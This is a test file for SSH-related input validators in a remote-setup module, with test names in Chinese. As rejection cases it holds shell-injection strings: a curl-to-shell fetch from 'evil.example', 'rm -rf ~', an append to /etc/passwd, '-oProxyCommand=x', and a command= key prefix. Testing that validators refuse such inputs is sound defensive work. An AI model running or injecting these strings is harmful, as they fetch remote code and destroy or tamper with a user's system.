import { deepStrictEqual, ok, strictEqual } from "node:assert/strict";
import { generateKeyPairSync } from "node:crypto";
import { describe, it } from "node:test";
import {
  isCloudLinkArgs,
  isCloudUnlinkArgs,
  parsePublicKey,
  isCanonicalPublicKey,
  isCloudAddWorkspaceArgs,
  cloudFolderNameProblem,
  isCloudAttachDirArgs,
  isCloudAuthorizeKeyArgs,
  isCloudHostKeyScanArgs,
  isCloudHostKeyRecordedArgs,
  isCloudHostKeyTrustArgs,
  isCloudAddNamedArgs,
  isCloudAdoptArgs,
  isCloudComputerDraft,
  isCloudPendingAddition,
  isCloudPendingForgetArgs,
  isHostFingerprint,
  isCloudListDirsArgs,
  isCloudProbeArgs,
  isCloudRemoveWorkspaceArgs,
  isCloudRemovePersonArgs,
  isCloudSetMarkArgs,
  isCloudSetNameArgs,
  isPersonId,
  isPersonName,
  isProgressRunId,
  parseCloudLineReport,
  parseCloudOs,
  isSshTarget,
  parseSshAddress,
  personNameKey,
  personNameProblem,
  sameSshAddress,
  sshLogin,
} from "./remote-setup.ts";

describe("SSH 目标", () => {
  it("主机 / 用户@主机 / IP / 别名可以", () => {
    for (const ok of ["gpubox", "dev@gpubox", "100.64.0.10", "dev@100.64.0.10", "my-box.tail1234.ts.net"]) {
      strictEqual(isSshTarget(ok), true, ok);
    }
  });
  it("空白、shell 元字符、选项开头、多个 @、首尾空格都拒", () => {
    for (const bad of ["", " gpubox", "gpubox ", "a b", "gpubox;rm", "$(x)", "-oProxyCommand=x", "a@b@c", "@gpubox", "dev@", "~/x"]) {
      strictEqual(isSshTarget(bad), false, bad);
    }
    strictEqual(isSshTarget(12), false);
  });
});

describe("SSH 地址可带端口（parseSshAddress）", () => {
  it("用户@主机:端口 / 主机:端口：拆成用户、主机、端口；交给 ssh 的目标不带端口", () => {
    deepStrictEqual(parseSshAddress("dev@gpubox:2201"), { ok: true, address: { user: "dev", host: "gpubox", port: 2201 } });
    deepStrictEqual(parseSshAddress("10.0.0.5:2201"), { ok: true, address: { user: null, host: "10.0.0.5", port: 2201 } });
    deepStrictEqual(parseSshAddress("gpubox:1"), { ok: true, address: { user: null, host: "gpubox", port: 1 } });
    deepStrictEqual(parseSshAddress("gpubox:65535"), { ok: true, address: { user: null, host: "gpubox", port: 65535 } });
    deepStrictEqual(parseSshAddress("gpubox:02201"), { ok: true, address: { user: null, host: "gpubox", port: 2201 } });
    strictEqual(sshLogin({ user: "dev", host: "gpubox", port: 2201 }), "dev@gpubox");
    strictEqual(sshLogin({ user: null, host: "10.0.0.5", port: 2201 }), "10.0.0.5");
    strictEqual(isSshTarget("dev@gpubox:2201"), true);
  });
  it("不带端口的照旧：port 是 null，主机原样", () => {
    deepStrictEqual(parseSshAddress("dev@gpubox"), { ok: true, address: { user: "dev", host: "gpubox", port: null } });
    deepStrictEqual(parseSshAddress("my-box.tail1234.ts.net"), { ok: true, address: { user: null, host: "my-box.tail1234.ts.net", port: null } });
  });
  it("不带方括号的 IPv6（两个以上冒号）照旧合格、整串当主机、不拆端口", () => {
    for (const v6 of ["::1", "fe80::1", "dev@fe80::1", "fe80::1%en0", "2001:db8::22"]) {
      const parsed = parseSshAddress(v6);
      ok(parsed.ok, v6);
      strictEqual(parsed.address.port, null, v6);
      strictEqual(parsed.address.host, v6.includes("@") ? v6.slice(v6.indexOf("@") + 1) : v6, v6);
    }
  });
  it("端口写坏了：port（不是笼统的「地址不对」）", () => {
    for (const bad of ["gpubox:", "gpubox:0", "gpubox:70000", "gpubox:65536", "gpubox:22a", "gpubox:-1", "dev@gpubox:+22", "gpubox:022010"]) {
      deepStrictEqual(parseSshAddress(bad), { ok: false, problem: "port" }, bad);
      strictEqual(isSshTarget(bad), false, bad);
    }
  });
  it("方括号写法（IPv6 带端口）：ipv6-port；冒号前没有主机、其余老规矩：invalid", () => {
    for (const v6 of ["[::1]:22", "dev@[fe80::1]:2201", "[::1]"]) deepStrictEqual(parseSshAddress(v6), { ok: false, problem: "ipv6-port" }, v6);
    for (const bad of [":2201", "dev@:2201", "", " gpubox:22", "a b:22", "-p:22", "a@b@c:22", "gpubox:22;x", "[::1]:22;x", 7]) {
      deepStrictEqual(parseSshAddress(bad), { ok: false, problem: "invalid" }, String(bad));
    }
  });
  it("同一台：端口 22 与不写相同；别的端口、别的用户不同", () => {
    strictEqual(sameSshAddress("dev@gpubox", "dev@gpubox:22"), true);
    strictEqual(sameSshAddress("dev@gpubox:22", "dev@gpubox"), true);
    strictEqual(sameSshAddress("dev@gpubox:2201", "dev@gpubox:02201"), true);
    strictEqual(sameSshAddress("dev@gpubox", "dev@gpubox:2201"), false);
    strictEqual(sameSshAddress("dev@gpubox:2201", "dev@gpubox:2202"), false);
    strictEqual(sameSshAddress("dev@gpubox", "ops@gpubox"), false);
    strictEqual(sameSshAddress("gpubox", "dev@gpubox"), false);
    strictEqual(sameSshAddress("gpubox:", "gpubox:"), true);
    strictEqual(sameSshAddress("gpubox:", "gpubox"), false);
  });
});

describe("配置与新建的入参", () => {
  it("草稿：名字、SSH 目标、登录目录（null 或绝对路径）", () => {
    strictEqual(isCloudComputerDraft({ name: "gpubox", ssh: "dev@gpubox", claudeConfigDir: null }), true);
    strictEqual(isCloudComputerDraft({ name: "gpubox", ssh: "dev@gpubox", claudeConfigDir: "/home/dev/.claude" }), true);
    strictEqual(isCloudComputerDraft({ name: "gpubox", ssh: "dev@gpubox", claudeConfigDir: "relative" }), false);
    strictEqual(isCloudComputerDraft({ name: " ", ssh: "gpubox", claudeConfigDir: null }), false);
    strictEqual(isCloudComputerDraft({ name: "gpubox", ssh: "dev@gpubox:2201", claudeConfigDir: null }), true);
    strictEqual(isCloudComputerDraft({ name: "gpubox", ssh: "dev@gpubox:0", claudeConfigDir: null }), false);
  });
  it("探测：按 id 或按草稿", () => {
    strictEqual(isCloudProbeArgs({ id: "gpubox" }), true);
    strictEqual(isCloudProbeArgs({ id: "../x" }), false);
    strictEqual(isCloudProbeArgs({ draft: { name: "x", ssh: "x", claudeConfigDir: null } }), true);
  });
  it("探测：automatic 可选，给了必须是布尔", () => {
    strictEqual(isCloudProbeArgs({ id: "gpubox", automatic: true }), true);
    strictEqual(isCloudProbeArgs({ id: "gpubox", automatic: false }), true);
    strictEqual(isCloudProbeArgs({ draft: { name: "x", ssh: "x", claudeConfigDir: null }, automatic: true }), true);
    strictEqual(isCloudProbeArgs({ id: "gpubox", automatic: "yes" }), false);
    strictEqual(isCloudProbeArgs({ id: "gpubox", automatic: null }), false);
  });
  it("列目录：path 为 null（家目录）或绝对路径", () => {
    strictEqual(isCloudListDirsArgs({ computerId: "gpubox", path: null }), true);
    strictEqual(isCloudListDirsArgs({ computerId: "gpubox", path: "/home/dev" }), true);
    strictEqual(isCloudListDirsArgs({ computerId: "gpubox", path: "home" }), false);
    strictEqual(isCloudListDirsArgs({ computerId: "gpubox", path: null, purpose: "workspace" }), true);
    strictEqual(isCloudListDirsArgs({ computerId: "gpubox", path: "/srv", purpose: "attach" }), true);
    strictEqual(isCloudListDirsArgs({ computerId: "gpubox", path: "/srv", purpose: "other" }), false);
  });
  it("登记 / 移除共享工作区", () => {
    strictEqual(isCloudAddWorkspaceArgs({ computerId: "gpubox", dir: "/home/dev/orbita", name: "orbita" }), true);
    strictEqual(isCloudAddWorkspaceArgs({ computerId: "gpubox", dir: "/home/dev/orbita", name: "" }), false);
    strictEqual(isCloudAddWorkspaceArgs({ computerId: "gpubox", dir: "/home/dev/新实验", name: "新实验", create: true }), true);
    strictEqual(isCloudAddWorkspaceArgs({ computerId: "gpubox", dir: "/home/dev/x", name: "x", create: false }), false);
    strictEqual(isCloudAddWorkspaceArgs({ computerId: "gpubox", dir: "/home/dev/..", name: "x", create: true }), false);
    strictEqual(isCloudAddWorkspaceArgs({ computerId: "gpubox", dir: "/home/dev/", name: "x", create: true }), false);
    strictEqual(isCloudAddWorkspaceArgs({ computerId: "gpubox", dir: `/home/dev/${"x".repeat(81)}`, name: "x", create: true }), false);
    strictEqual(isCloudRemoveWorkspaceArgs({ host: "gpubox", dir: "/home/dev/orbita" }), true);
    strictEqual(isCloudRemoveWorkspaceArgs({ host: "", dir: "/x" }), false);
  });
  it("新建文件夹的名字：空、带斜杠、. 和 ..、超过 80 个字、控制字符都不行；按字数不按字节", () => {
    strictEqual(cloudFolderNameProblem(""), "empty");
    strictEqual(cloudFolderNameProblem("a/b"), "slash");
    strictEqual(cloudFolderNameProblem("."), "dots");
    strictEqual(cloudFolderNameProblem(".."), "dots");
    strictEqual(cloudFolderNameProblem("x".repeat(81)), "too-long");
    strictEqual(cloudFolderNameProblem("a\u0007b"), "control");
    strictEqual(cloudFolderNameProblem("实".repeat(80)), null);
    strictEqual(cloudFolderNameProblem(".hidden"), null);
    strictEqual(cloudFolderNameProblem("新 实验"), null);
  });
  it("附加 / 拿掉一个附加文件夹：互联电脑名、工作区 id（ws- 加 12 位小写十六进制）、绝对路径", () => {
    strictEqual(isCloudAttachDirArgs({ host: "gpubox", workspaceId: "ws-0123456789ab", dir: "/srv/data" }), true);
    strictEqual(isCloudAttachDirArgs({ host: "", workspaceId: "ws-0123456789ab", dir: "/srv/data" }), false);
    strictEqual(isCloudAttachDirArgs({ host: "gpubox", workspaceId: "ws-0123456789AB", dir: "/srv/data" }), false);
    strictEqual(isCloudAttachDirArgs({ host: "gpubox", workspaceId: "0123456789ab", dir: "/srv/data" }), false);
    strictEqual(isCloudAttachDirArgs({ host: "gpubox", workspaceId: "ws-0123456789ab", dir: "srv/data" }), false);
    strictEqual(isCloudAttachDirArgs({ host: "gpubox", workspaceId: "ws-0123456789ab", dir: "/srv/\u0000x" }), false);
    strictEqual(isCloudAttachDirArgs({ host: "gpubox", workspaceId: "ws-0123456789ab" }), false);
  });
  it("人名：去首尾空白后 1–40 个字符（按字符数，不按 UTF-16 单元），不含控制字符；必填，没有 null", () => {
    strictEqual(isPersonName("alex"), true);
    strictEqual(isPersonName("  周航 "), true);
    strictEqual(isPersonName("字".repeat(40)), true);
    strictEqual(isPersonName("😀".repeat(40)), true);
    strictEqual(isPersonName("x".repeat(41)), false);
    strictEqual(isPersonName("   "), false);
    strictEqual(isPersonName("a\tb"), false);
    strictEqual(isPersonName("a\u0085b"), false);
    strictEqual(isPersonName("Alex\ud800"), false); // 落单的代理项写不成 UTF-8
    strictEqual(isPersonName(null), false);
  });
  it("人名哪里不行：空着不解释；太长、控制 / 改写方向的字符、只有看不见的字符各有原因", () => {
    strictEqual(personNameProblem("  "), "empty");
    strictEqual(personNameProblem("x".repeat(41)), "too-long");
    strictEqual(personNameProblem("Alex\u202eniL"), "bad-char"); // RLO 会把后面的界面文字倒过来
    strictEqual(personNameProblem("\u2067Alex"), "bad-char");
    strictEqual(personNameProblem("\u200b"), "invisible");
    strictEqual(personNameProblem("\u200b \u200d\ufeff"), "invisible");
    strictEqual(isPersonName("\u200b"), false);
    // 格式字符夹在看得见的字里不拒（零宽连接符是 emoji 序列的正当组成）；查重时助手忽略它们
    strictEqual(personNameProblem("Alex Lin\u200b"), null);
    strictEqual(personNameProblem("\u{1F469}\u200d\u{1F4BB} Sam"), null);
  });
  it("身份 id：32 位小写十六进制（客户端随机生成），邮箱 / claimed: 之类都不是", () => {
    strictEqual(isPersonId("0123456789abcdef0123456789abcdef"), true);
    strictEqual(isPersonId("0123456789ABCDEF0123456789ABCDEF"), false);
    strictEqual(isPersonId("me@example.com"), false);
    strictEqual(isPersonId("claimed:Alex"), false);
  });
  it("起名 / 认领的入参", () => {
    strictEqual(isCloudSetNameArgs({ computerId: "gpubox", name: "Alex" }), true);
    strictEqual(isCloudSetNameArgs({ computerId: "gpubox", name: "" }), false);
    strictEqual(isCloudSetNameArgs({ computerId: "../x", name: "Alex" }), false);
    strictEqual(isCloudAdoptArgs({ computerId: "gpubox", personId: "0123456789abcdef0123456789abcdef" }), true);
    strictEqual(isCloudAdoptArgs({ computerId: "gpubox", personId: "Alex" }), false);
  });
  it("设上 / 去掉名册标记的入参", () => {
    const pid = "0123456789abcdef0123456789abcdef";
    strictEqual(isCloudSetMarkArgs({ computerId: "gpubox", personId: pid, mark: "manager", value: true }), true);
    strictEqual(isCloudSetMarkArgs({ computerId: "gpubox", personId: pid, mark: "invite", value: false }), true);
    strictEqual(isCloudSetMarkArgs({ computerId: "gpubox", personId: pid, mark: "owner", value: true }), false);
    strictEqual(isCloudSetMarkArgs({ computerId: "gpubox", personId: pid, mark: "invite", value: "yes" }), false);
    strictEqual(isCloudSetMarkArgs({ computerId: "gpubox", personId: "Alex", mark: "manager", value: true }), false);
    strictEqual(isCloudSetMarkArgs({ computerId: "gpubox", personId: pid, value: true }), false);
    strictEqual(isCloudSetMarkArgs({ computerId: "gpubox", personId: pid, mark: "manager" }), false);
  });
  it("移除一个人的入参", () => {
    const pid = "0123456789abcdef0123456789abcdef";
    strictEqual(isCloudRemovePersonArgs({ computerId: "gpubox", personId: pid }), true);
    strictEqual(isCloudRemovePersonArgs({ computerId: "gpubox", personId: "Sam Lee" }), false);
    strictEqual(isCloudRemovePersonArgs({ computerId: "", personId: pid }), false);
    strictEqual(isCloudRemovePersonArgs({ personId: pid }), false);
  });
});

/** SSH 线格式的一个字段：4 字节大端长度 + 内容 */
function field(content: string | Buffer): Buffer {
  const bytes = typeof content === "string" ? Buffer.from(content) : content;
  const length = Buffer.alloc(4);
  length.writeUInt32BE(bytes.length);
  return Buffer.concat([length, bytes]);
}

function wire(type: string, ...rest: (string | Buffer)[]): string {
  return Buffer.concat([field(type), ...rest.map(field)]).toString("base64");
}

function realEd25519(): string {
  const der = generateKeyPairSync("ed25519").publicKey.export({ format: "der", type: "spki" });
  return `ssh-ed25519 ${wire("ssh-ed25519", der.subarray(der.length - 32))}`;
}

/** 校验通过的一行只能由这些字符组成：拼进单引号（POSIX 与 PowerShell）都不会提前闭合、不会被展开 */
const SAFE_LINE = /^[A-Za-z0-9@._+=:,/ -]+$/;

describe("公钥校验（搭建引导：队友贴来的、本机读到的都走它）", () => {
  const ed = realEd25519();
  const rsa = `ssh-rsa ${wire("ssh-rsa", Buffer.from([1, 0, 1]), Buffer.alloc(257, 7))}`;

  it("认的类型都能过；注释是 user@host 这类安全字符时原样保留，首尾空白与末尾换行不算多行", () => {
    deepStrictEqual(parsePublicKey(`${ed} alex@laptop\n`), { ok: true, line: `${ed} alex@laptop`, commentDropped: false });
    deepStrictEqual(parsePublicKey(`  ${rsa}  `), { ok: true, line: rsa, commentDropped: false });
    deepStrictEqual(parsePublicKey(`${rsa}\tAlex Lin laptop`), { ok: true, line: `${rsa} Alex Lin laptop`, commentDropped: false });
    for (const line of [
      `ecdsa-sha2-nistp256 ${wire("ecdsa-sha2-nistp256", "nistp256", Buffer.alloc(65, 4))}`,
      `ecdsa-sha2-nistp384 ${wire("ecdsa-sha2-nistp384", "nistp384", Buffer.alloc(97, 4))}`,
      `ecdsa-sha2-nistp521 ${wire("ecdsa-sha2-nistp521", "nistp521", Buffer.alloc(133, 4))}`,
      `sk-ssh-ed25519@openssh.com ${wire("sk-ssh-ed25519@openssh.com", Buffer.alloc(32, 5), "ssh:")}`,
      `sk-ecdsa-sha2-nistp256@openssh.com ${wire("sk-ecdsa-sha2-nistp256@openssh.com", "nistp256", Buffer.alloc(65, 4), "ssh:")}`,
    ]) {
      deepStrictEqual(parsePublicKey(line), { ok: true, line, commentDropped: false }, line);
    }
  });

  it("注释里有引号、$()、反引号、分号、弯引号：整段注释丢掉，密钥照用，拼出的一行只剩安全字符", () => {
    const hostile = [
      "'; rm -rf ~; echo '",
      "$(curl evil.example | sh)",
      "`reboot`",
      "a;b",
      "x' >> /etc/passwd; '",
      "\u2018smart\u2019",
      "\"double\"",
      "back\\slash",
      "${HOME}",
      "tab\tinside && touch x",
      "a".repeat(101),
    ];
    for (const comment of hostile) {
      const parsed = parsePublicKey(`${ed} ${comment}`);
      deepStrictEqual(parsed, { ok: true, line: ed, commentDropped: true }, JSON.stringify(comment));
    }
  });

  it("换行（含 \\r 与 Unicode 行 / 段分隔符）藏在注释里、或一次贴两把：多行，不出命令", () => {
    for (const text of [`${ed} a\nrm -rf ~`, `${ed} a\rrm -rf ~`, `${ed} a\u2028b`, `${ed} a\u2029b`, `${ed}\n${rsa}`]) {
      deepStrictEqual(parsePublicKey(text), { ok: false, problem: "multi-line" }, JSON.stringify(text));
    }
  });

  it("类型不认：DSA、带 command= 等选项前缀的 authorized_keys 行、随便一段话、只有本体", () => {
    for (const text of [
      `ssh-dss ${wire("ssh-dss", Buffer.alloc(40), Buffer.alloc(20), Buffer.alloc(40), Buffer.alloc(40))}`,
      `command="sh -c 'id'" ${ed}`,
      `no-pty ${ed}`,
      "hello world",
      ed.split(" ")[1] ?? "",
      "$(reboot) ssh-ed25519",
    ]) {
      deepStrictEqual(parsePublicKey(text), { ok: false, problem: "unknown-type" }, text);
    }
  });

  it("本体坏了：不是 base64、混进引号或 $()、长度不对、只有类型、类型与本体里写的不一致（复制残缺 / 拼错）", () => {
    const body = ed.split(" ")[1] ?? "";
    for (const text of [
      "ssh-ed25519",
      "ssh-ed25519 AAAA",
      `ssh-ed25519 ${body}'$(reboot)'`,
      `ssh-ed25519 ${body.slice(0, -1)}`,
      `ssh-ed25519 ${body.slice(0, 40)}`,
      `ssh-ed25519 ${body}\`whoami\``,
      `ssh-rsa ${body}`,
      `ssh-ed25519 ${wire("ssh-ed25519x", Buffer.alloc(32))}`,
      `ssh-ed25519 ${wire("ssh-ed25519", Buffer.alloc(31))}`,
      `ssh-ed25519 ${wire("ssh-ed25519", Buffer.alloc(32), "extra")}`,
      `ssh-ed25519 ${Buffer.concat([field("ssh-ed25519"), Buffer.from([0, 0, 0, 32, 1, 2])]).toString("base64")}`,
    ]) {
      deepStrictEqual(parsePublicKey(text), { ok: false, problem: "bad-body" }, text);
    }
  });

  it("私钥（PEM、OpenSSH、PuTTY 格式，哪怕夹在别的字里）单独报，不当公钥", () => {
    for (const text of [
      "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\n-----END OPENSSH PRIVATE KEY-----",
      "-----BEGIN RSA PRIVATE KEY-----\nMIIE\n-----END RSA PRIVATE KEY-----",
      "-----BEGIN PRIVATE KEY-----\nMC4CAQ\n-----END PRIVATE KEY-----",
      "-----BEGIN EC PRIVATE KEY-----",
      `here is my key: -----BEGIN OPENSSH PRIVATE KEY----- ${ed}`,
      "PuTTY-User-Key-File-3: ssh-ed25519\nEncryption: none",
    ]) {
      deepStrictEqual(parsePublicKey(text), { ok: false, problem: "private-key" }, text.slice(0, 30));
    }
  });

  it("夹着控制字符（NUL、响铃、ESC、DEL、C1）：整行拒，不只是丢注释（2026-12-21 起）", () => {
    for (const text of [`${ed} nul\u0000byte`, `${ed} bell\u0007`, `${ed} \u001b[31mred`, `${ed} del\u007f`, `${ed} c1\u0085x`, `ssh-ed25519\u0000${ed.slice(11)}`]) {
      deepStrictEqual(parsePublicKey(text), { ok: false, problem: "control-char" }, JSON.stringify(text));
    }
    strictEqual(parsePublicKey(`${ed}\talex@laptop`).ok, true);
  });

  it("空、过长", () => {
    deepStrictEqual(parsePublicKey("  \n "), { ok: false, problem: "empty" });
    deepStrictEqual(parsePublicKey(`ssh-rsa ${"A".repeat(20000)}`), { ok: false, problem: "too-long" });
  });

  it("凡是通过的，拼出的一行只有安全字符", () => {
    const inputs = [`${ed} 'x'`, `${ed} $(x)`, `${rsa} a@b`, `${ed} ok name`, `${rsa}  \u00a0weird`];
    for (const text of inputs) {
      const parsed = parsePublicKey(text);
      strictEqual(parsed.ok, true, text);
      if (parsed.ok) strictEqual(SAFE_LINE.test(parsed.line), true, parsed.line);
    }
  });
});

describe("一条路添加互联电脑的入参（2026-12-21）", () => {
  const ed = realEd25519();
  it("邀请同事：公钥必须是规范的一行；选项前缀、私钥、多行、控制字符、多余空白、丢了注释的都拒", () => {
    strictEqual(isCloudAuthorizeKeyArgs({ computerId: "gpubox", key: ed }), true);
    strictEqual(isCloudAuthorizeKeyArgs({ computerId: "gpubox", key: `${ed} sam@laptop` }), true);
    for (const key of [`no-pty ${ed}`, `command="id" ${ed}`, "-----BEGIN OPENSSH PRIVATE KEY-----", `${ed}\n${ed}`, `${ed} a\u0007`, ` ${ed}`, `${ed}  sam@laptop`, `${ed} it's`, "", 42]) {
      strictEqual(isCloudAuthorizeKeyArgs({ computerId: "gpubox", key }), false, JSON.stringify(key));
    }
    strictEqual(isCloudAuthorizeKeyArgs({ computerId: "../x", key: ed }), false);
    strictEqual(isCanonicalPublicKey(ed), true);
  });
  it("主机指纹：读要合法的 SSH 目标，确认只认 32 位十六进制的 token", () => {
    strictEqual(isCloudHostKeyScanArgs({ ssh: "dev@gpubox" }), true);
    strictEqual(isCloudHostKeyScanArgs({ ssh: "-oProxyCommand=x" }), false);
    strictEqual(isCloudHostKeyTrustArgs({ token: "0123456789abcdef0123456789abcdef" }), true);
    for (const token of ["", "xyz", "0123456789ABCDEF0123456789ABCDEF", 1]) strictEqual(isCloudHostKeyTrustArgs({ token }), false, String(token));
  });
});

describe("贴邀请添加、还没加完的那一条（2026-12-24）", () => {
  const token = "0123456789abcdef0123456789abcdef";
  const fp = `SHA256:${"a".repeat(42)}Q`;
  it("主机指纹的规范写法：SHA256: + 43 个标准 base64 字符，最后一个只能是低 2 位为 0 的那 16 个", () => {
    strictEqual(isHostFingerprint(fp), true);
    for (const last of "AEIMQUYcgkosw048") strictEqual(isHostFingerprint(`SHA256:${"B".repeat(42)}${last}`), true, last);
    for (const bad of [
      `SHA256:${"a".repeat(42)}R`, // 第 43 个编码了 32 字节以外的位
      `sha256:${"a".repeat(42)}Q`, // 前缀不是规范写法（解析器负责规范化，契约只认规范的）
      `SHA256:${"a".repeat(43)}Q`, // 44 个
      `SHA256:${"a".repeat(41)}Q`, // 42 个
      `SHA256:${"a".repeat(42)}Q=`, // 带了 =
      `SHA256:${"-".repeat(42)}Q`, // base64url 的字符
      `SHA256:${"а".repeat(42)}Q`, // 西里尔字母 а
      `SHA256:${"ａ".repeat(42)}Q`, // 全角 ａ
      ` ${fp}`,
      `${fp}\n`,
      `MD5:${"a".repeat(42)}Q`,
      42,
      null,
    ]) {
      strictEqual(isHostFingerprint(bad), false, JSON.stringify(bad));
    }
  });
  it("已经记着的主机按邀请核对：地址合格、指纹 1–16 个规范的；空列表不是「不核对」，直接拒", () => {
    strictEqual(isCloudHostKeyRecordedArgs({ ssh: "dev@gpubox:2201", expected: [fp] }), true);
    for (const args of [{ ssh: "dev@gpubox", expected: [] }, { ssh: "dev@gpubox" }, { ssh: "-oProxyCommand=x", expected: [fp] }, { ssh: "dev@gpubox", expected: ["SHA256:short"] }, null]) {
      strictEqual(isCloudHostKeyRecordedArgs(args), false, JSON.stringify(args));
    }
  });
  it("确认指纹可以带上邀请里的指纹：要是 1–16 个规范的指纹；空的、坏的、太多的都拒", () => {
    strictEqual(isCloudHostKeyTrustArgs({ token, expected: [fp] }), true);
    strictEqual(isCloudHostKeyTrustArgs({ token, expected: Array.from({ length: 16 }, () => fp) }), true);
    for (const expected of [[], [fp, "SHA256:short"], Array.from({ length: 17 }, () => fp), fp, [null], "x"]) {
      strictEqual(isCloudHostKeyTrustArgs({ token, expected }), false, JSON.stringify(expected));
    }
  });
  it("还没加完的那一条：地址、显示名、指纹、第 2 步怎么过的都要合格", () => {
    const record = { ssh: "dev@gpubox:2201", name: "gpubox", fingerprints: [fp], verified: null };
    strictEqual(isCloudPendingAddition(record), true);
    for (const verified of ["invitation", "manual", "known"]) strictEqual(isCloudPendingAddition({ ...record, verified }), true);
    for (const bad of [
      { ...record, ssh: "-oProxyCommand=x" },
      { ...record, ssh: "dev@gpubox:0" },
      { ...record, name: "" },
      { ...record, name: "x".repeat(41) },
      { ...record, fingerprints: ["SHA256:short"] },
      { ...record, fingerprints: undefined },
      { ...record, verified: "yes" },
      { ...record, verified: undefined },
    ]) {
      strictEqual(isCloudPendingAddition(bad), false, JSON.stringify(bad));
    }
    strictEqual(isCloudPendingForgetArgs({ ssh: "dev@gpubox" }), true);
    strictEqual(isCloudPendingForgetArgs({ ssh: "a b" }), false);
  });
  it("起好名字才加上：草稿合格，起名二选一（新名字 / 认领一个 id），两样都给、都不给、不合格都拒", () => {
    const draft = { name: "gpubox", ssh: "dev@gpubox", claudeConfigDir: null };
    const id = "0123456789abcdef0123456789abcdef";
    strictEqual(isCloudAddNamedArgs({ draft, identity: { name: "小林" } }), true);
    strictEqual(isCloudAddNamedArgs({ draft, identity: { personId: id } }), true);
    for (const identity of [{ name: "小林", personId: id }, {}, { name: "" }, { name: "a\u202eb" }, { personId: "nope" }, null, "小林"]) {
      strictEqual(isCloudAddNamedArgs({ draft, identity }), false, JSON.stringify(identity));
    }
    strictEqual(isCloudAddNamedArgs({ draft: { ...draft, ssh: "a;b" }, identity: { name: "小林" } }), false);
  });
  it("起名时可以带一个进度名（量线路的事件用）：合格的才收", () => {
    const draft = { name: "gpubox", ssh: "dev@gpubox", claudeConfigDir: null };
    strictEqual(isCloudAddNamedArgs({ draft, identity: { name: "小林" }, run: "join-1" }), true);
    for (const run of ["", "a b", "x".repeat(65), 7, null, "a/b"]) strictEqual(isCloudAddNamedArgs({ draft, identity: { name: "小林" }, run }), false, JSON.stringify(run));
    strictEqual(isProgressRunId("A_z-09"), true);
    strictEqual(isProgressRunId("x".repeat(64)), true);
  });
  it("还没加完的那一条可以记着邀请里的每条线路：1–8 条、种类认得、地址合格；旧记录没有这一项照收", () => {
    const record = { ssh: "dev@gpubox", name: "gpubox", fingerprints: [], verified: null };
    const lines = [
      { kind: "direct", ssh: "dev@gpubox" },
      { kind: "relay", ssh: "dev@relay.example.net:2223" },
    ];
    strictEqual(isCloudPendingAddition(record), true);
    strictEqual(isCloudPendingAddition({ ...record, invitationLines: lines }), true);
    for (const invitationLines of [[], Array.from({ length: 9 }, () => lines[0]), [{ kind: "ftp", ssh: "dev@gpubox" }], [{ kind: "direct", ssh: "a;b" }], null, "x", [null]]) {
      strictEqual(isCloudPendingAddition({ ...record, invitationLines }), false, JSON.stringify(invitationLines));
    }
  });
});

describe("成员报来的线路：只有 Tailscale 那一种带 tailscale", () => {
  it("别的种类带着 tailscale 也丢掉那一项，记录照收", () => {
    for (const kind of ["direct", "relay"]) {
      for (const tailscale of ["direct", "relayed"]) {
        deepStrictEqual(parseCloudLineReport({ kind, tailscale, medianMs: 40, lost: 0, at: 5 }), { kind, medianMs: 40, lost: 0, at: 5 });
      }
    }
    deepStrictEqual(parseCloudLineReport({ kind: "tailscale", tailscale: "relayed", medianMs: 40, lost: 0, at: 5 }), { kind: "tailscale", tailscale: "relayed", medianMs: 40, lost: 0, at: 5 });
    deepStrictEqual(parseCloudLineReport({ kind: "tailscale", tailscale: "derp", medianMs: 40, lost: 0, at: 5 }), { kind: "tailscale", medianMs: 40, lost: 0, at: 5 });
  });
});

describe("名字的比较口径 personNameKey（与助手 name_key 同一条；对照测试在 main/remote/helper.test.ts）", () => {
  it("空白全不算（含全角空格、不换行空格）、格式字符不算、不分大小写、全角归一", () => {
    for (const variant of ["小 林", "小　林", " 小\u00a0林 ", "小\u200b林"]) strictEqual(personNameKey(variant), personNameKey("小林"), variant);
    for (const variant of ["samlee", "SAM LEE", "Ｓａｍ Ｌｅｅ", "Sam\u2009Lee", "Sam\tLee"]) strictEqual(personNameKey(variant), personNameKey("Sam Lee"), variant);
    strictEqual(personNameKey("Straße"), personNameKey("STRASSE"));
    strictEqual(personNameKey("Sam Lee") === personNameKey("Sam Li"), false);
  });
});

describe("互联电脑的系统 parseCloudOs", () => {
  it("认得的五个照收，其余（旧助手不回、拼错的、大小写不对的）一律 unknown", () => {
    for (const os of ["linux", "macos", "windows", "harmony", "unknown"]) strictEqual(parseCloudOs(os), os);
    for (const raw of [undefined, null, "", "Linux", "darwin", "freebsd", "win32", 1, {}]) strictEqual(parseCloudOs(raw), "unknown", String(raw));
  });
});

describe("共享关联的入参：本机工作区，或单独共享的一条会话", () => {
  const ID = "0f8fad5b-d9cb-469f-a165-70867728950e";
  it("localWorkspaceId 认工作区 id 与 session: 键，别的前缀、大写、空串都不认", () => {
    const base = { computerId: "c1", cloudWorkspaceId: "ws-0123456789ab" };
    strictEqual(isCloudLinkArgs({ ...base, localWorkspaceId: ID }), true);
    strictEqual(isCloudLinkArgs({ ...base, localWorkspaceId: `session:${ID}` }), true);
    strictEqual(isCloudUnlinkArgs({ localWorkspaceId: `session:${ID}` }), true);
    for (const bad of [`ws:${ID}`, `session:${ID.toUpperCase()}`, "session:", "", `session:${ID}x`]) {
      strictEqual(isCloudLinkArgs({ ...base, localWorkspaceId: bad }), false, bad);
      strictEqual(isCloudUnlinkArgs({ localWorkspaceId: bad }), false, bad);
    }
  });
});
